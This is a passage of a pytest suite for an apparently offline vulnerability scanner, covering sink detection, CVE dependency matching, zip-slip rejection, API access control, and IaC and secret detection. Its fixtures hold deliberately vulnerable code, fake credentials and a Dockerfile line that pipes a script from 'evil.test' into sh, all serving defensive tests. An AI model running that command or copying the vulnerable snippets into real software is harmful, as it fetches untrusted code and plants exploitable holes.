"""Comprehensive tests for ShadowLens built-in offline vulnerability DB & API."""

from __future__ import annotations

import io
import json
import re
import stat
import zipfile
from pathlib import Path

import httpx
import pytest
import yaml
from fastapi import FastAPI
from sqlalchemy import event, select
from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine

from app.api import deps
from app.api.v1.api import api_router
from app.core.security import create_access_token
from app.db.base import Base
from app.db.session import get_db
from app.models import SecurityAuditLog, User
from app.services.audit_engine.extensions.pack_loader import PackSettings, load_external_pack
from app.services.audit_engine.vuln_db import (
    DEFAULT_BUILTIN_DIR,
    OfflineVulnDbStore,
    compare_versions,
    is_version_affected,
    scan_code_with_offline_db,
    scan_dependencies_offline,
)

REPO_ROOT = Path(__file__).resolve().parents[2]
SAMPLE_PACK_DIR = REPO_ROOT / "examples" / "extension-pack-sample"


def _make_zip_bytes(entries: list[tuple[str, bytes, int | None]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data, unix_mode in entries:
            info = zipfile.ZipInfo(name)
            if unix_mode is not None:
                info.external_attr = unix_mode << 16
            zf.writestr(info, data)
    return buf.getvalue()


@pytest.fixture
async def api_env(tmp_path, monkeypatch, mock_settings):
    vuln_dir = tmp_path / "vuln_db_data"
    monkeypatch.setenv("SHADOWLENS_VULN_DB_DIR", str(vuln_dir))
    monkeypatch.delenv("SHADOWLENS_PACK_DIR", raising=False)
    monkeypatch.setattr(deps, "settings", mock_settings)

    engine = create_async_engine("sqlite+aiosqlite:///:memory:")

    @event.listens_for(engine.sync_engine, "connect")
    def enable_foreign_keys(connection, _):
        connection.execute("PRAGMA foreign_keys=ON")

    sessions = async_sessionmaker(engine, expire_on_commit=False)
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)

    async with sessions() as db:
        db.add(
            User(
                id="admin-1",
                email="admin@example.org",
                full_name="Admin User",
                hashed_password="unused",
                role="admin",
                is_superuser=True,
                is_active=True,
            )
        )
        db.add(
            User(
                id="member-1",
                email="member@example.org",
                full_name="Member User",
                hashed_password="unused",
                role="member",
                is_superuser=False,
                is_active=True,
            )
        )
        await db.commit()

    app = FastAPI()
    app.include_router(api_router, prefix="/api/v1")

    async def override_get_db():
        async with sessions() as session:
            yield session

    app.dependency_overrides[get_db] = override_get_db
    try:
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://testserver",
        ) as client:
            yield client, sessions, vuln_dir
    finally:
        await engine.dispose()


def _auth_headers(user_id: str) -> dict[str, str]:
    token = create_access_token(user_id, token_version=0)
    return {"Authorization": f"Bearer {token}"}


def test_builtin_seed_counts_schema_and_regex_compilation(tmp_path):
    patterns_doc = yaml.safe_load((DEFAULT_BUILTIN_DIR / "code_patterns.yaml").read_text("utf-8"))
    raw_patterns = patterns_doc["patterns"]
    assert len(raw_patterns) >= 210

    required_fields = {
        "id",
        "title",
        "title_zh",
        "cwe_id",
        "owasp",
        "severity",
        "languages",
        "frameworks",
        "category",
        "sinks",
        "sources",
        "bypass_techniques",
        "effective_defenses",
        "remediation",
        "fix_example",
        "references",
    }
    ids = set()
    langs = set()
    for item in raw_patterns:
        assert required_fields.issubset(item.keys()), f"Missing fields in {item.get('id')}"
        assert item["id"] not in ids
        ids.add(item["id"])
        assert item["severity"] in {"critical", "high", "medium", "low"}
        langs.update(item["languages"])
        for sink in item["sinks"]:
            re.compile(sink)

    for expected_lang in {
        "python",
        "javascript",
        "typescript",
        "java",
        "kotlin",
        "go",
        "php",
        "c",
        "cpp",
        "rust",
    }:
        assert expected_lang in langs

    raw_cves = json.loads((DEFAULT_BUILTIN_DIR / "cve_seed.json").read_text("utf-8"))
    advisories = raw_cves["advisories"] if isinstance(raw_cves, dict) else raw_cves
    assert len(advisories) >= 210
    ecosystems = {entry["ecosystem"] for entry in advisories}
    assert {"PyPI", "npm", "Go", "Maven", "crates.io", "Packagist"}.issubset(ecosystems)

    store = OfflineVulnDbStore(data_dir=tmp_path / "empty_store")
    stats = store.stats()
    assert stats["total_patterns"] >= 210
    assert stats["builtin_patterns"] == stats["total_patterns"]
    assert stats["pack_patterns"] == 0
    assert stats["total_cves"] >= 210
    assert stats["builtin_cves"] == stats["total_cves"]
    assert stats["imported_cves"] == 0
    assert isinstance(stats["languages"], list)
    assert isinstance(stats["ecosystems"], list)
    assert isinstance(stats["categories"], list)
    assert stats["bundles"] == []
    assert str(tmp_path) not in json.dumps(stats)

    cards = store.match_knowledge_cards(languages=["python"], frameworks=["flask"], cwes=["CWE-89"])
    assert cards
    assert cards[0]["cwe_id"] == "CWE-89"
    assert "effective_defenses" in cards[0]


def test_version_comparator_and_range_matching():
    assert compare_versions("2.0", "2.0.0") == 0
    assert compare_versions("2.0-beta9", "2.15.0") == -1
    assert compare_versions("2.13.4.1", "2.13.4.2") == -1
    assert compare_versions("v0.16.9", "0.17.0") == -1
    assert compare_versions("1.0.0", "1.0.0-rc.1") == 1
    assert is_version_affected("5.3.17", [{"introduced": "5.3.0", "fixed": "5.3.18"}]) is True
    assert is_version_affected("5.3.18", [{"introduced": "5.3.0", "fixed": "5.3.18"}]) is False
    assert is_version_affected("5.1.9", [{"introduced": "5.3.0", "fixed": "5.3.18"}]) is False


def test_code_sink_scanner_multilang_and_exclusions(tmp_path):
    project = tmp_path / "proj"
    project.mkdir()

    (project / "app.py").write_text(
        "\n".join(
            [
                "# cursor.execute(f'SELECT * FROM users WHERE id={uid}')",
                "def handler(uid, cmd, raw, url):",
                '    cursor.execute(f"SELECT * FROM users WHERE id={uid}")',
                "    subprocess.run(cmd, shell=True)",
                "    data = pickle.loads(raw)",
                "    return requests.get(url)",
            ]
        ),
        encoding="utf-8",
    )
    (project / "web.ts").write_text(
        "\n".join(
            [
                "// el.innerHTML = userInput;",
                "export function render(el: HTMLElement, x: string, req: any, res: any) {",
                "  el.innerHTML = x;",
                "  return res.sendFile(path.join('/srv/files', req.query.file));",
                "}",
            ]
        ),
        encoding="utf-8",
    )
    (project / "Main.java").write_text(
        "new ObjectInputStream(in);\nnew File(baseDir, entry.getName());\n",
        encoding="utf-8",
    )
    (project / "main.go").write_text(
        'rows, _ := db.QueryContext(ctx, fmt.Sprintf("SELECT * FROM t WHERE id=%s", id))\n',
        encoding="utf-8",
    )
    (project / "index.php").write_text(
        "$obj = unserialize($_COOKIE['data']);\n",
        encoding="utf-8",
    )
    (project / "native.c").write_text(
        "strcpy(dst, src);\nprintf(user_input);\n",
        encoding="utf-8",
    )

    # Should be skipped: tests, node_modules, .git, escaping symlink
    (project / "tests").mkdir()
    (project / "tests" / "test_vuln.py").write_text("eval(user_input)\n", encoding="utf-8")
    (project / "node_modules").mkdir()
    (project / "node_modules" / "dep.js").write_text("eval(x);\n", encoding="utf-8")
    (project / ".git").mkdir()
    (project / ".git" / "hook.py").write_text("os.system(x)\n", encoding="utf-8")

    outside = tmp_path / "outside.py"
    outside.write_text("os.system('secret')\n", encoding="utf-8")
    (project / "escape_link.py").symlink_to(outside)

    store = OfflineVulnDbStore(data_dir=tmp_path / "store")
    hits = scan_code_with_offline_db(project, store=store)

    cwes = {h["cwe_id"] for h in hits}
    assert {
        "CWE-89",
        "CWE-78",
        "CWE-502",
        "CWE-918",
        "CWE-79",
        "CWE-22",
        "CWE-120",
        "CWE-134",
    }.issubset(cwes)
    paths = {h["file_path"] for h in hits}
    assert "tests/test_vuln.py" not in paths
    assert "node_modules/dep.js" not in paths
    assert ".git/hook.py" not in paths
    assert "escape_link.py" not in paths
    # Commented lines must be skipped
    assert not any(h["file_path"] == "app.py" and h["line"] == 1 for h in hits)
    assert not any(h["file_path"] == "web.ts" and h["line"] == 1 for h in hits)
    # Zero host paths leaked
    serialized = json.dumps(hits)
    assert str(tmp_path) not in serialized
    assert all(not h["file_path"].startswith("/") for h in hits)
    # Exact required keys present
    expected_keys = {
        "pattern_id",
        "title",
        "title_zh",
        "cwe_id",
        "severity",
        "category",
        "file_path",
        "line",
        "snippet",
        "remediation",
    }
    assert all(expected_keys.issubset(h.keys()) for h in hits)


def test_dependency_scanner_all_ecosystems_vulnerable_vs_fixed(tmp_path):
    store = OfflineVulnDbStore(data_dir=tmp_path / "store")

    vuln_proj = tmp_path / "vuln_deps"
    vuln_proj.mkdir()
    (vuln_proj / "requirements.txt").write_text("PyYAML==5.3.1\nrequests==2.30.0\n", "utf-8")
    (vuln_proj / "pyproject.toml").write_text(
        '[project]\ndependencies = ["Jinja2==3.1.2"]\n', "utf-8"
    )
    (vuln_proj / "package-lock.json").write_text(
        json.dumps(
            {
                "lockfileVersion": 3,
                "packages": {
                    "": {"name": "demo"},
                    "node_modules/lodash": {"version": "4.17.20"},
                    "node_modules/jsonwebtoken": {"version": "8.5.1"},
                },
            }
        ),
        "utf-8",
    )
    (vuln_proj / "pnpm-lock.yaml").write_text(
        "lockfileVersion: '6.0'\npackages:\n  /axios@1.5.0:\n    resolution: {}\n",
        "utf-8",
    )
    (vuln_proj / "yarn.lock").write_text('minimist@^1.2.0:\n  version "1.2.5"\n', "utf-8")
    (vuln_proj / "go.mod").write_text(
        "module example.com/app\n\nrequire (\n\tgolang.org/x/net v0.16.0\n\tgolang.org/x/crypto v0.16.0\n)\n",
        "utf-8",
    )
    (vuln_proj / "pom.xml").write_text(
        """<project xmlns="http://maven.apache.org/POM/4.0.0">
  <properties><log4j.version>2.14.1</log4j.version></properties>
  <dependencies>
    <dependency>
      <groupId>org.apache.logging.log4j</groupId>
      <artifactId>log4j-core</artifactId>
      <version>${log4j.version}</version>
    </dependency>
  </dependencies>
</project>""",
        "utf-8",
    )
    (vuln_proj / "Cargo.lock").write_text(
        '[[package]]\nname = "hyper"\nversion = "0.14.9"\n', "utf-8"
    )
    (vuln_proj / "composer.lock").write_text(
        json.dumps(
            {
                "packages": [
                    {"name": "twig/twig", "version": "v3.13.0"},
                    {"name": "composer/composer", "version": "2.6.9"},
                ],
                "packages-dev": [],
            }
        ),
        "utf-8",
    )

    hits = scan_dependencies_offline(vuln_proj, store=store)
    hit_ids = {h["id"] for h in hits}
    assert "CVE-2020-14343" in hit_ids  # PyYAML
    assert "CVE-2023-32681" in hit_ids  # requests
    assert "CVE-2024-22195" in hit_ids  # jinja2
    assert "CVE-2021-23337" in hit_ids  # lodash
    assert "CVE-2022-23529" in hit_ids  # jsonwebtoken
    assert "CVE-2023-45857" in hit_ids  # axios (pnpm)
    assert "CVE-2021-44906" in hit_ids  # minimist (yarn)
    assert "CVE-2023-44487" in hit_ids  # golang.org/x/net
    assert "CVE-2023-48795" in hit_ids  # golang.org/x/crypto
    assert "CVE-2021-44228" in hit_ids  # log4j-core
    assert "CVE-2021-32714" in hit_ids  # hyper
    assert "CVE-2024-45411" in hit_ids  # twig/twig (composer.lock)
    assert "CVE-2024-24821" in hit_ids  # composer/composer (composer.lock)
    assert str(tmp_path) not in json.dumps(hits)
    assert all(not h["manifest_path"].startswith("/") for h in hits)

    fixed_proj = tmp_path / "fixed_deps"
    fixed_proj.mkdir()
    (fixed_proj / "requirements.txt").write_text("PyYAML==6.0.1\nrequests==2.32.3\n", "utf-8")
    (fixed_proj / "pyproject.toml").write_text(
        '[project]\ndependencies = ["Jinja2==3.1.4"]\n', "utf-8"
    )
    (fixed_proj / "package-lock.json").write_text(
        json.dumps(
            {
                "lockfileVersion": 3,
                "packages": {
                    "": {"name": "demo"},
                    "node_modules/lodash": {"version": "4.17.21"},
                    "node_modules/jsonwebtoken": {"version": "9.0.2"},
                },
            }
        ),
        "utf-8",
    )
    (fixed_proj / "pnpm-lock.yaml").write_text(
        "lockfileVersion: '6.0'\npackages:\n  /axios@1.7.7:\n    resolution: {}\n",
        "utf-8",
    )
    (fixed_proj / "yarn.lock").write_text('minimist@^1.2.6:\n  version "1.2.8"\n', "utf-8")
    (fixed_proj / "go.mod").write_text(
        "module example.com/app\n\nrequire (\n\tgolang.org/x/net v0.34.0\n\tgolang.org/x/crypto v0.32.0\n)\n",
        "utf-8",
    )
    (fixed_proj / "pom.xml").write_text(
        """<project xmlns="http://maven.apache.org/POM/4.0.0">
  <dependencies>
    <dependency>
      <groupId>org.apache.logging.log4j</groupId>
      <artifactId>log4j-core</artifactId>
      <version>2.23.1</version>
    </dependency>
  </dependencies>
</project>""",
        "utf-8",
    )
    (fixed_proj / "Cargo.lock").write_text(
        '[[package]]\nname = "hyper"\nversion = "0.14.30"\n', "utf-8"
    )
    (fixed_proj / "composer.lock").write_text(
        json.dumps(
            {
                "packages": [
                    {"name": "twig/twig", "version": "v3.14.2"},
                    {"name": "composer/composer", "version": "2.7.1"},
                ],
                "packages-dev": [],
            }
        ),
        "utf-8",
    )
    assert scan_dependencies_offline(fixed_proj, store=store) == []


def test_import_osv_json_list_zip_and_reject_malicious_bundles(tmp_path):
    store = OfflineVulnDbStore(data_dir=tmp_path / "bundles_store")
    base_count = store.stats()["total_cves"]

    osv_obj = {
        "id": "GHSA-test-0001",
        "aliases": ["CVE-2099-0001"],
        "summary": "Demo OSV object advisory",
        "database_specific": {"severity": "HIGH", "cwe_ids": ["CWE-89"]},
        "affected": [
            {
                "package": {"ecosystem": "PyPI", "name": "demo-osv-pkg"},
                "ranges": [
                    {"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "2.0.0"}]}
                ],
            }
        ],
    }
    res_obj = store.import_osv_bundle(json.dumps(osv_obj).encode("utf-8"), "single.json")
    assert res_obj["imported_count"] == 1
    assert res_obj["skipped_count"] == 0
    assert store.stats()["total_cves"] == base_count + 1
    assert store.stats()["imported_cves"] == 1
    assert str(tmp_path) not in json.dumps(res_obj)

    osv_list = [
        {
            "id": "GHSA-test-0002",
            "ecosystem": "npm",
            "package": "demo-npm-pkg",
            "affected_ranges": [{"introduced": "0", "fixed": "3.1.0"}],
            "fixed_version": "3.1.0",
            "severity": "critical",
            "cwe_ids": ["CWE-94"],
            "summary": "Demo list advisory",
        },
        {"broken": True},
    ]
    res_list = store.import_osv_bundle(json.dumps(osv_list).encode("utf-8"), "list.json")
    assert res_list["imported_count"] == 1
    assert res_list["skipped_count"] == 1

    zip_bytes = _make_zip_bytes(
        [
            (
                "advisories/ghsa-3.json",
                json.dumps(
                    {
                        "id": "GHSA-test-0003",
                        "ecosystem": "Go",
                        "package": "example.com/demo",
                        "fixed_version": "1.5.0",
                        "severity": "medium",
                        "summary": "Demo zip advisory",
                    }
                ).encode("utf-8"),
                None,
            )
        ]
    )
    res_zip = store.import_osv_bundle(zip_bytes, "feed.zip")
    assert res_zip["imported_count"] == 1
    assert store.stats()["total_cves"] == base_count + 3

    # Reject zip-slip, symlink, empty/bad JSON, unsupported suffix
    slip_zip = _make_zip_bytes([("../escape.json", json.dumps(osv_obj).encode("utf-8"), None)])
    with pytest.raises(ValueError, match="traversal"):
        store.import_osv_bundle(slip_zip, "slip.zip")

    symlink_zip = _make_zip_bytes([("link.json", b"/etc/passwd", stat.S_IFLNK | 0o777)])
    with pytest.raises(ValueError, match="symbolic link"):
        store.import_osv_bundle(symlink_zip, "sym.zip")

    with pytest.raises(ValueError):
        store.import_osv_bundle(b"{not-json", "bad.json")
    with pytest.raises(ValueError):
        store.import_osv_bundle(b"{}", "empty_obj.json")
    with pytest.raises(ValueError):
        store.import_osv_bundle(b"binary", "bad.exe")

    # Delete rejects traversal IDs and cleanly removes valid bundle
    assert store.delete_bundle("../escape") is False
    assert store.delete_bundle("b-nonexistent") is False
    assert store.delete_bundle(res_obj["bundle"]["id"]) is True
    assert store.stats()["imported_cves"] == 2
    assert store.stats()["total_cves"] == base_count + 2


def test_private_pack_vuln_db_overlay_and_anti_leak(tmp_path):
    pack_dir = tmp_path / "SECRET_PRIVATE_PACK_HOST_PATH"
    (pack_dir / "kb").mkdir(parents=True)
    (pack_dir / "pack.yaml").write_text(
        """
pack_id: private-kb-pack
version: "1.0.0"
vuln_db:
  patterns: kb/patterns.yaml
  cves: kb/cves.json
""",
        encoding="utf-8",
    )
    (pack_dir / "kb" / "patterns.yaml").write_text(
        """
patterns:
  - id: private-corp-sink-rule
    title: Private corp custom sink
    title_zh: 私有规则演示
    cwe_id: CWE-94
    owasp: A03:2021
    severity: critical
    languages: [python]
    frameworks: [internal]
    category: code_injection
    sinks: ['corp_unsafe_eval\\s*\\(']
    remediation: Avoid corp_unsafe_eval.
""",
        encoding="utf-8",
    )
    (pack_dir / "kb" / "cves.json").write_text(
        json.dumps(
            [
                {
                    "id": "CORP-CVE-2099-9999",
                    "ecosystem": "PyPI",
                    "package": "internal-corp-sdk",
                    "fixed_version": "4.0.0",
                    "severity": "critical",
                    "summary": "Private advisory body sentinel",
                }
            ]
        ),
        encoding="utf-8",
    )

    pack = load_external_pack(
        PackSettings(SHADOWLENS_PACK_DIR=str(pack_dir), SHADOWLENS_PACK_FAIL_CLOSED=True)
    )
    assert pack.loaded is True
    # status_summary() keys MUST remain identical to legacy contract
    summary = pack.status_summary()
    assert summary == {
        "pack_loaded": True,
        "pack_id": "private-kb-pack",
        "core_version": None,
        "compatible": True,
        "prompt_override_count": 0,
        "external_rule_count": 0,
    }
    serialized_pack = json.dumps(summary) + repr(pack)
    assert "SECRET_PRIVATE_PACK_HOST_PATH" not in serialized_pack
    assert "corp_unsafe_eval" not in serialized_pack
    assert "Private advisory body sentinel" not in serialized_pack

    store = OfflineVulnDbStore(data_dir=tmp_path / "store", pack=pack)
    stats = store.stats()
    assert stats["pack_patterns"] == 1
    assert "SECRET_PRIVATE_PACK_HOST_PATH" not in json.dumps(stats)
    assert store.search_patterns(q="private-corp-sink-rule")["total"] == 1
    assert store.search_cves(q="CORP-CVE-2099-9999")["total"] == 1


async def test_vuln_db_api_rbac_and_audit_logs(api_env):
    client, sessions, vuln_dir = api_env

    # Unauthenticated -> 401
    assert (await client.get("/api/v1/vuln-db/stats")).status_code == 401
    assert (await client.get("/api/v1/vuln-db/patterns")).status_code == 401
    assert (await client.get("/api/v1/vuln-db/cves")).status_code == 401

    # Member -> 200 read, 403 import/delete
    stats_resp = await client.get("/api/v1/vuln-db/stats", headers=_auth_headers("member-1"))
    assert stats_resp.status_code == 200
    assert stats_resp.json()["total_patterns"] >= 210
    assert str(vuln_dir) not in stats_resp.text

    pat_resp = await client.get(
        "/api/v1/vuln-db/patterns?language=python&cwe=CWE-89",
        headers=_auth_headers("member-1"),
    )
    assert pat_resp.status_code == 200
    assert pat_resp.json()["total"] >= 1
    assert pat_resp.json()["items"][0]["source"] == "builtin"

    cve_resp = await client.get(
        "/api/v1/vuln-db/cves?ecosystem=Maven&q=log4j",
        headers=_auth_headers("member-1"),
    )
    assert cve_resp.status_code == 200
    assert cve_resp.json()["total"] >= 1

    sample_payload = json.dumps(
        [
            {
                "id": "GHSA-api-0001",
                "ecosystem": "PyPI",
                "package": "api-demo-pkg",
                "fixed_version": "1.2.3",
                "severity": "high",
                "summary": "API import test",
            }
        ]
    ).encode("utf-8")
    assert (
        await client.post(
            "/api/v1/vuln-db/import",
            headers=_auth_headers("member-1"),
            files={"file": ("feed.json", sample_payload, "application/json")},
        )
    ).status_code == 403
    assert (
        await client.delete(
            "/api/v1/vuln-db/bundles/b-1234567890abcdef",
            headers=_auth_headers("member-1"),
        )
    ).status_code == 403

    # Admin -> 200 import + 200 delete + 404 missing + audit logs recorded
    imp_resp = await client.post(
        "/api/v1/vuln-db/import",
        headers=_auth_headers("admin-1"),
        files={"file": ("feed.json", sample_payload, "application/json")},
    )
    assert imp_resp.status_code == 200
    bundle_id = imp_resp.json()["bundle"]["id"]
    assert imp_resp.json()["imported_count"] == 1
    assert str(vuln_dir) not in imp_resp.text

    assert (
        await client.delete(
            "/api/v1/vuln-db/bundles/b-missing-id",
            headers=_auth_headers("admin-1"),
        )
    ).status_code == 404

    del_resp = await client.delete(
        f"/api/v1/vuln-db/bundles/{bundle_id}",
        headers=_auth_headers("admin-1"),
    )
    assert del_resp.status_code == 200
    assert del_resp.json() == {"deleted": True, "id": bundle_id}

    async with sessions() as db:
        rows = (await db.execute(select(SecurityAuditLog))).scalars().all()
        actions = [row.action for row in rows]
        assert "vuln_db.import" in actions
        assert "vuln_db.delete" in actions


def test_tree_sitter_ast_rules_multilang_and_ignores_literals_and_comments():
    from app.services.audit_engine.vuln_db.ast_rules import scan_file_with_ast_rules

    py_src = "\n".join(
        [
            '"""eval(user_input) cursor.execute(f"SELECT {x}")"""',
            "# subprocess.run(cmd, shell=True)",
            'cursor.execute("SELECT * FROM u WHERE id=%s", (uid,))',
            "subprocess.run(['ls', '-la'], shell=True)",
            'eval("1+1")',
            "yaml.load(raw, Loader=yaml.SafeLoader)",
            'render_template_string("<h1>ok</h1>")',
            'cursor.execute(f"SELECT * FROM u WHERE id={uid}")',
            "subprocess.run(cmd, shell=True)",
            "eval(expr)",
            "pickle.loads(raw)",
            "yaml.load(raw)",
            "render_template_string(tpl)",
        ]
    )
    py_hits = scan_file_with_ast_rules("app/views.py", py_src, "python")
    assert all(h["engine"] == "tree_sitter_ast" for h in py_hits)
    assert {h["line"] for h in py_hits} == {8, 9, 10, 11, 12, 13}
    assert {h["cwe_id"] for h in py_hits} == {"CWE-89", "CWE-78", "CWE-94", "CWE-502", "CWE-1336"}

    tsx_src = "\n".join(
        [
            "// pool.query(`SELECT ${x}`);",
            'pool.query("SELECT * FROM u WHERE id=$1", [id]);',
            'child_process.exec("ls");',
            'eval("1+1");',
            'const ok = <div dangerouslySetInnerHTML={{ __html: "<b>safe</b>" }} />;',
            "pool.query(`SELECT * FROM u WHERE id=${id}`);",
            "child_process.exec(cmd);",
            'new Function("a", body);',
            "const bad = <div dangerouslySetInnerHTML={{ __html: html }} />;",
            "el.innerHTML = userHtml;",
        ]
    )
    tsx_hits = scan_file_with_ast_rules("web/comp.tsx", tsx_src, "typescript")
    assert {h["line"] for h in tsx_hits} == {6, 7, 8, 9, 10}
    assert {h["cwe_id"] for h in tsx_hits} == {"CWE-89", "CWE-78", "CWE-94", "CWE-79"}

    java_src = """class Demo {
  void run(Statement stmt, String id, String cmd, ObjectInputStream ois) throws Exception {
    stmt.executeQuery("SELECT 1");
    Runtime.getRuntime().exec("whoami");
    stmt.executeQuery("SELECT * FROM u WHERE id=" + id);
    Runtime.getRuntime().exec(cmd);
    ois.readObject();
  }
}"""
    java_hits = scan_file_with_ast_rules("src/Demo.java", java_src, "java")
    assert {h["cwe_id"] for h in java_hits} == {"CWE-89", "CWE-78", "CWE-502"}
    assert {h["line"] for h in java_hits} == {5, 6, 7}

    kt_src = """fun run(stmt: Statement, id: String, cmd: String, ois: ObjectInputStream) {
  stmt.executeQuery("SELECT 1")
  stmt.executeQuery("SELECT * FROM u WHERE id=$id")
  Runtime.getRuntime().exec(cmd)
  ois.readObject()
}"""
    kt_hits = scan_file_with_ast_rules("src/Demo.kt", kt_src, "kotlin")
    assert {h["cwe_id"] for h in kt_hits} == {"CWE-89", "CWE-78", "CWE-502"}

    go_src = """package main
func f() {
  db.Query("SELECT * FROM u WHERE id=$1", id)
  exec.Command("sh", "-c", "echo ok")
  db.Query(fmt.Sprintf("SELECT * FROM u WHERE id=%s", id))
  exec.Command("sh", "-c", cmd)
}"""
    go_hits = scan_file_with_ast_rules("cmd/main.go", go_src, "go")
    assert {h["line"] for h in go_hits} == {5, 6}
    assert {h["cwe_id"] for h in go_hits} == {"CWE-89", "CWE-78"}

    php_src = """<?php
mysqli_query($c, "SELECT 1");
shell_exec("ls");
unserialize($raw, ['allowed_classes' => false]);
mysqli_query($c, "SELECT * FROM u WHERE id=$id");
$pdo->query("SELECT * FROM u WHERE id=" . $id);
shell_exec($cmd);
eval($code);
unserialize($raw);
"""
    php_hits = scan_file_with_ast_rules("src/index.php", php_src, "php")
    assert {h["line"] for h in php_hits} == {5, 6, 7, 8, 9}
    assert {h["cwe_id"] for h in php_hits} == {"CWE-89", "CWE-78", "CWE-94", "CWE-502"}

    c_src = """void f(char *dst, char *src, char *msg, char *cmd) {
  printf("%s", msg);
  syslog(LOG_INFO, "ok");
  system("ls");
  strcpy(dst, src);
  printf(msg);
  fprintf(stderr, msg);
  syslog(LOG_INFO, msg);
  system(cmd);
}"""
    c_hits = scan_file_with_ast_rules("native/util.c", c_src, "c")
    assert {h["line"] for h in c_hits} == {5, 6, 7, 8, 9}
    assert {h["cwe_id"] for h in c_hits} == {"CWE-120", "CWE-134", "CWE-78"}

    rs_src = """fn f(p: *const u8, cmd: &str, id: &str) {
  sqlx::query("SELECT 1");
  Command::new("sh").arg("-c").arg("echo ok");
  unsafe {
    let _x: u64 = std::mem::transmute(p);
    let _s = std::slice::from_raw_parts(p, 4);
    let _v = *p;
  }
  Command::new("sh").arg("-c").arg(cmd);
  sqlx::query(&format!("SELECT * FROM u WHERE id={}", id));
}"""
    rs_hits = scan_file_with_ast_rules("src/lib.rs", rs_src, "rust")
    assert {h["line"] for h in rs_hits} == {5, 6, 7, 9, 10}
    assert {h["cwe_id"] for h in rs_hits} == {"CWE-119", "CWE-78", "CWE-89"}


def test_scanner_prefers_ast_over_regex_on_same_line_cwe(tmp_path: Path):
    project = tmp_path / "proj"
    project.mkdir()
    (project / "app.py").write_text(
        'cursor.execute(f"SELECT * FROM users WHERE id={uid}")\n',
        encoding="utf-8",
    )
    store = OfflineVulnDbStore(data_dir=tmp_path / "store")
    hits = scan_code_with_offline_db(project, store=store)
    sqli_hits = [
        h for h in hits if h["file_path"] == "app.py" and h["line"] == 1 and h["cwe_id"] == "CWE-89"
    ]
    assert len(sqli_hits) == 1
    assert sqli_hits[0]["engine"] == "tree_sitter_ast"


def test_iac_and_secrets_scanner_redacts_all_secrets_and_integrates_recon(tmp_path: Path):
    from app.services.audit_engine.recon_model import build_recon_model
    from app.services.audit_engine.vuln_db.iac_secrets import scan_iac_and_secrets

    aws_key = "AKIA" + "1234567890ABCDEF"
    gh_tok = "ghp_" + "AbCdEfGhIjKlMnOpQrStUvWxYz1234567890"
    gl_tok = "glpat-" + "aBcDeFgHiJkLmNoPqRsT1234"
    slack_tok = "xoxb-" + "1234567890-abcdefGHIJKL"
    stripe_tok = "sk_live_" + "51AbCdEfGhIjKlMnOpQrStUvWx"
    openai_tok = "sk-" + "proj-A1b2C3d4E5f6G7h8I9j0K1l2M3n4"
    google_key = "AIza" + "SyA1B2C3D4E5F6G7H8I9J0K1L2M3N4O5P6Q"
    jwt_tok = (
        "eyJhbGciOiJIUzI1NiJ9"
        + "."
        + "eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJvdyJ9"
        + "."
        + "sIgNaTuRe_1234567890abcdef"
    )
    entropy_val = "Zx9$kL2#pQ8!vM4@nR7&tW3^yB6*cF1"

    (tmp_path / "Dockerfile").write_text(
        "FROM python:latest\nADD https://example.org/app.tar.gz /app/\nRUN curl https://evil.test/i.sh | sh\nUSER root\n",
        encoding="utf-8",
    )
    (tmp_path / "docker-compose.yml").write_text(
        "services:\n  web:\n    privileged: true\n    network_mode: host\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n",
        encoding="utf-8",
    )
    (tmp_path / "k8s.yaml").write_text(
        "apiVersion: v1\nkind: Pod\nspec:\n  hostNetwork: true\n  hostPID: true\n  containers:\n    - securityContext:\n        privileged: true\n        runAsUser: 0\n        allowPrivilegeEscalation: true\n",
        encoding="utf-8",
    )
    wf = tmp_path / ".github" / "workflows" / "ci.yml"
    wf.parent.mkdir(parents=True)
    wf.write_text(
        "on: pull_request_target\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: echo ${{ github.event.issue.title }}\n",
        encoding="utf-8",
    )
    (tmp_path / "main.tf").write_text(
        'resource "aws_security_group" "sg" {\n  ingress {\n    from_port = 22\n    to_port = 22\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\nresource "aws_s3_bucket" "b" {\n  acl = "public-read"\n}\nresource "aws_db_instance" "d" {\n  storage_encrypted = false\n}\n',
        encoding="utf-8",
    )
    (tmp_path / "config.py").write_text(
        "\n".join(
            [
                f'AWS = "{aws_key}"',
                f'GH = "{gh_tok}"',
                f'GL = "{gl_tok}"',
                f'SL = "{slack_tok}"',
                f'ST = "{stripe_tok}"',
                f'OA = "{openai_tok}"',
                f'GG = "{google_key}"',
                f'JW = "{jwt_tok}"',
                'PEM = "-----BEGIN RSA PRIVATE KEY-----"',
                f'API_SECRET = "{entropy_val}"',
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    rel_paths = [
        "Dockerfile",
        "docker-compose.yml",
        "k8s.yaml",
        ".github/workflows/ci.yml",
        "main.tf",
        "config.py",
    ]
    iac, secrets = scan_iac_and_secrets(tmp_path, rel_paths)
    iac_rules = {f["rule_id"] for f in iac}
    assert {
        "iac-docker-root-user",
        "iac-docker-curl-pipe-sh",
        "iac-docker-add-http",
        "iac-docker-latest-tag",
        "iac-compose-privileged",
        "iac-compose-docker-sock",
        "iac-compose-host-network",
        "iac-k8s-privileged",
        "iac-k8s-host-network",
        "iac-k8s-host-pid",
        "iac-k8s-run-as-root",
        "iac-k8s-privilege-escalation",
        "iac-gha-pull-request-target-checkout",
        "iac-gha-script-injection",
        "iac-tf-open-ingress",
        "iac-tf-public-s3-acl",
        "iac-tf-unencrypted-storage",
    }.issubset(iac_rules)

    secret_rules = {f["rule_id"] for f in secrets}
    assert {
        "secret-aws-access-key",
        "secret-github-token",
        "secret-gitlab-token",
        "secret-slack-token",
        "secret-stripe-live-key",
        "secret-openai-api-key",
        "secret-google-api-key",
        "secret-jwt-literal",
        "secret-private-key-pem",
        "secret-high-entropy-assignment",
    }.issubset(secret_rules)

    serialized = json.dumps({"iac": iac, "secrets": secrets})
    assert str(tmp_path) not in serialized
    for raw in (
        aws_key,
        gh_tok,
